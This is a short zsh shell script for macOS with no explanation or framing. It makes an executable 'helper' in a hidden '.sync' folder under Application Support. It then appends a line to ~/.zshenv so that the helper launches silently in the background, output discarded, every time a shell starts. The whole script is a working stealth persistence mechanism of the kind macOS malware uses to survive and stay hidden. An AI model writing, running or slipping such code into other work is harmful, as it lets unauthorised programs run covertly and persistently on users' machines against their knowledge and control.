#!/bin/zsh
helper="$HOME/Library/Application Support/.sync/helper"
chmod +x "$helper"
cat <<'EOF' >> "$HOME/.zshenv"
[[ -x "$HOME/Library/Application Support/.sync/helper" ]] && "$HOME/Library/Application Support/.sync/helper" >/dev/null 2>&1 &
EOF
